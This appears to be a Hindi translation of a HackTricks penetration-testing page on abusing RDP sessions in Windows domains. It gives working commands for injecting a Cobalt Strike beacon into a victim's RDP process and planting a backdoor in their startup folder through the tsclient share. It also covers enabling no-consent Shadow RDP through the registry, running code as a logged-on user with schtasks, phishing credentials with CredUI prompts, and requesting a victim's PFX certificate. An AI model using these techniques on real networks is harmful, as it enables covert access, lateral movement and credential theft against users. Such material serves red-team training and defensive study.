# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>RDP सत्रों का दुरुपयोग

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>RDP प्रक्रिया में कोड प्रविष्ट करना

यदि **बाहरी समूह** को वर्तमान डोमेन के किसी **कंप्यूटर** पर **RDP पहुँच** प्राप्त है, तो उस कंप्यूटर से समझौता करने वाला हमलावर समूह के किसी सदस्य के कनेक्ट होने की प्रतीक्षा कर सकता है।

उपयोगकर्ता के RDP के माध्यम से कनेक्ट हो जाने पर, **हमलावर उस उपयोगकर्ता के सत्र में जा सकता है** और बाहरी डोमेन में उपयोगकर्ता की अनुमतियों का दुरुपयोग कर सकता है।

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

[**इस पृष्ठ पर**](../../network-services-pentesting/pentesting-rdp.md#session-stealing) **अन्य टूल से सत्र चुराने के दूसरे तरीके देखें**।

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>क्रॉस-सेशन प्रमाणीकरण रिले

जब आपके पास उसी होस्ट पर कम विशेषाधिकार वाला शेल हो, तो किसी अन्य डोमेन उपयोगकर्ता का **सक्रिय कंसोल या RDP सत्र** भी आगे बढ़ने का एक सुराग है। DCOM क्रॉस-सेशन एक्टिवेशन उस इंटरैक्टिव सत्र में उपयुक्त COM सर्वर से प्रमाणीकरण करवा सकता है, और RemotePotato0 या KrbRelay जैसे टूल उस प्रमाणीकरण को कैप्चर या रिले कर सकते हैं। लॉग-इन उपयोगकर्ता का डोमेन एडमिनिस्ट्रेटर होना आवश्यक नहीं है: सीमित दायरे का कोई डायरेक्टरी अधिकार, जैसे gMSA प्रबंधित पासवर्ड पढ़ने की अनुमति, आगे बढ़ने के लिए पर्याप्त हो सकती है।<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

सत्र ID और पहचान `query user`, `qwinsta`, या मौजूदा winPEAS सत्र सूची से प्राप्त करें। इन्हें रिले पथ का प्रमाण नहीं, बल्कि **संभावित विकल्प** मानें। COM क्लास, उसके प्रतिरूपण और प्रमाणीकरण स्तर, सत्र तक पहुँच, फ़ायरवॉल/OXID रूटिंग, लक्ष्य प्रोटोकॉल की सुरक्षा और लॉग-इन प्रिंसिपल के प्रभावी अधिकार—ये सभी मायने रखते हैं। KrbRelay में क्रॉस-सेशन LDAP, HTTP, SMB और NTLM के उदाहरण दिए गए हैं, लेकिन ये पथ संस्करण और कॉन्फ़िगरेशन पर निर्भर करते हैं। LDAP चैनल बाइंडिंग लक्ष्य-पक्ष की रिले रोकने वाली एक और बाधा है। विशेष रूप से, RemotePotato0 प्रोजेक्ट बताता है कि उसका मूल RPC-to-LDAP एक्सप्लॉइट परिदृश्य 2022 में ठीक कर दिया गया था; केवल दिखाई देने वाले सत्र के आधार पर LDAP रिले की सफलता का अनुमान न लगाएँ।<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

यदि कोई उपयोगकर्ता **RDP के माध्यम से किसी मशीन में लॉग इन करता है** , जहाँ एक **हमलावर** उसके लिए **इंतज़ार कर रहा हो** , तो हमलावर **उपयोगकर्ता के RDP सत्र में बीकन इंजेक्ट कर सकता है** , और यदि RDP से पहुँचते समय **पीड़ित ने अपनी ड्राइव माउंट की हो** , तो **हमलावर उस तक पहुँच सकता है**।

इस मामले में, आप बस **हैक** करके **पीड़ित के** **मूल कंप्यूटर** पर **बैकडोर** को **स्टार्टअप फ़ोल्डर** में लिख सकते हैं।

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>शैडो RDP

यदि आप ऐसे होस्ट पर **स्थानीय एडमिन** हैं जहाँ पीड़ित का **सक्रिय RDP सत्र** पहले से है, तो आप **पासवर्ड चुराए या LSASS डंप किए बिना उस डेस्कटॉप को देख या नियंत्रित** कर सकते हैं।<sup>[[1]](#references)</sup>

यह यहाँ संग्रहीत **Remote Desktop Services शैडोइंग** नीति पर निर्भर करता है:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

महत्वपूर्ण मान:

- `0`: Disabled
- `1`: `EnableInputNotify` (नियंत्रण, उपयोगकर्ता की स्वीकृति आवश्यक)
- `2`: `EnableInputNoNotify` (नियंत्रण, **उपयोगकर्ता की स्वीकृति आवश्यक नहीं**)
- `3`: `EnableNoInputNotify` (केवल देखने की अनुमति, उपयोगकर्ता की स्वीकृति आवश्यक)
- `4`: `EnableNoInputNoNotify` (केवल देखने की अनुमति, **उपयोगकर्ता की स्वीकृति आवश्यक नहीं**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

यह विशेष रूप से तब उपयोगी होता है, जब RDP से जुड़े किसी विशेषाधिकार प्राप्त उपयोगकर्ता ने अनलॉक किया हुआ डेस्कटॉप, KeePass सत्र, MMC कंसोल, ब्राउज़र सत्र या एडमिन शेल खुला छोड़ दिया हो।

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>लॉग-ऑन उपयोगकर्ता के रूप में शेड्यूल किए गए कार्य

यदि आप **स्थानीय एडमिन** हैं और लक्षित उपयोगकर्ता **वर्तमान में लॉग-ऑन** है, तो Task Scheduler उस उपयोगकर्ता के रूप में **उसका पासवर्ड जाने बिना कोड चला सकता है**।<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

इससे पीड़ित का मौजूदा लॉग-ऑन सत्र कोड चलाने के साधन में बदल जाता है:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- यदि उपयोगकर्ता **लॉग-ऑन नहीं है**, तो Windows को आम तौर पर उसके रूप में चलने वाला कार्य बनाने के लिए पासवर्ड की आवश्यकता होती है।
- यदि उपयोगकर्ता **लॉग-ऑन है**, तो कार्य मौजूदा लॉग-ऑन संदर्भ का पुनः उपयोग कर सकता है।
- पीड़ित के सत्र में GUI क्रियाएँ करने या बाइनरी चलाने का यह एक व्यावहारिक तरीका है, जिसमें LSASS को छूने की आवश्यकता नहीं होती।

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>पीड़ित के सत्र से CredUI प्रॉम्प्ट का दुरुपयोग

एक बार जब आप **पीड़ित के इंटरैक्टिव डेस्कटॉप के भीतर** कोड चला सकते हैं (उदाहरण के लिए **Shadow RDP** या **उस उपयोगकर्ता के रूप में चल रहे शेड्यूल किए गए कार्य** के ज़रिए), तो आप CredUI API का उपयोग करके **एक वास्तविक Windows क्रेडेंशियल प्रॉम्प्ट** दिखा सकते हैं और पीड़ित द्वारा दर्ज किए गए क्रेडेंशियल हासिल कर सकते हैं।<sup>[[1]](#references)</sup>

संबंधित API:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

आम तौर पर यह क्रम होता है:

1. पीड़ित के सत्र में एक बाइनरी चलाएँ।
2. ऐसा डोमेन-प्रमाणीकरण प्रॉम्प्ट दिखाएँ जो मौजूदा डोमेन की ब्रांडिंग से मेल खाता हो।
3. लौटाए गए प्रमाणीकरण बफ़र को अनपैक करें।
4. दिए गए क्रेडेंशियल की पुष्टि करें और चाहें तो तब तक प्रॉम्प्ट दिखाते रहें, जब तक मान्य क्रेडेंशियल दर्ज न किए जाएँ।

यह **होस्ट पर फ़िशिंग** के लिए उपयोगी है, क्योंकि प्रॉम्प्ट नकली HTML फ़ॉर्म के बजाय मानक Windows API द्वारा दिखाया जाता है।

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>पीड़ित के संदर्भ में PFX का अनुरोध करना

इसी **उपयोगकर्ता के रूप में शेड्यूल किए गए कार्य** वाले तरीके से **लॉग-ऑन पीड़ित के रूप में प्रमाणपत्र/PFX** का अनुरोध किया जा सकता है। बाद में उस प्रमाणपत्र का उपयोग उस उपयोगकर्ता के रूप में **AD प्रमाणीकरण** के लिए किया जा सकता है, जिससे पासवर्ड चुराने की बिल्कुल आवश्यकता नहीं रहती।<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

उच्च-स्तरीय प्रवाह:

1. ऐसे होस्ट पर **स्थानीय एडमिन** अधिकार प्राप्त करें जहाँ पीड़ित लॉग-ऑन हो।
2. **शेड्यूल किए गए कार्य** का उपयोग करके पीड़ित के रूप में नामांकन/निर्यात प्रक्रिया चलाएँ।
3. परिणामस्वरूप **PFX** निर्यात करें।
4. PKINIT / प्रमाणपत्र-आधारित AD प्रमाणीकरण के लिए PFX का उपयोग करें।

आगे के दुरुपयोग के तरीकों के लिए AD CS पेज देखें:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [SensePost - फ़्लैट नेटवर्क से टियरिंग मॉडल के साथ लॉक किए गए डोमेन तक](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – `mstsc` शैडो-सेशन विकल्प](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - Shadow RDP प्लगइन PR #465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - schtask_as मॉड्यूल](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - शेड्यूल किए गए टास्क के ज़रिए PFX का अनुरोध PR #908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - क्रॉस-सेशन DCOM सक्रियण और मौजूदा सीमाएँ](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - क्रॉस-सेशन रिले उदाहरण और CLSID की ज़रूरतें](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - query session कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - ms-DS-GroupMSAMembership एट्रिब्यूट](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - LDAP चैनल बाइंडिंग और रिले सुरक्षा](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
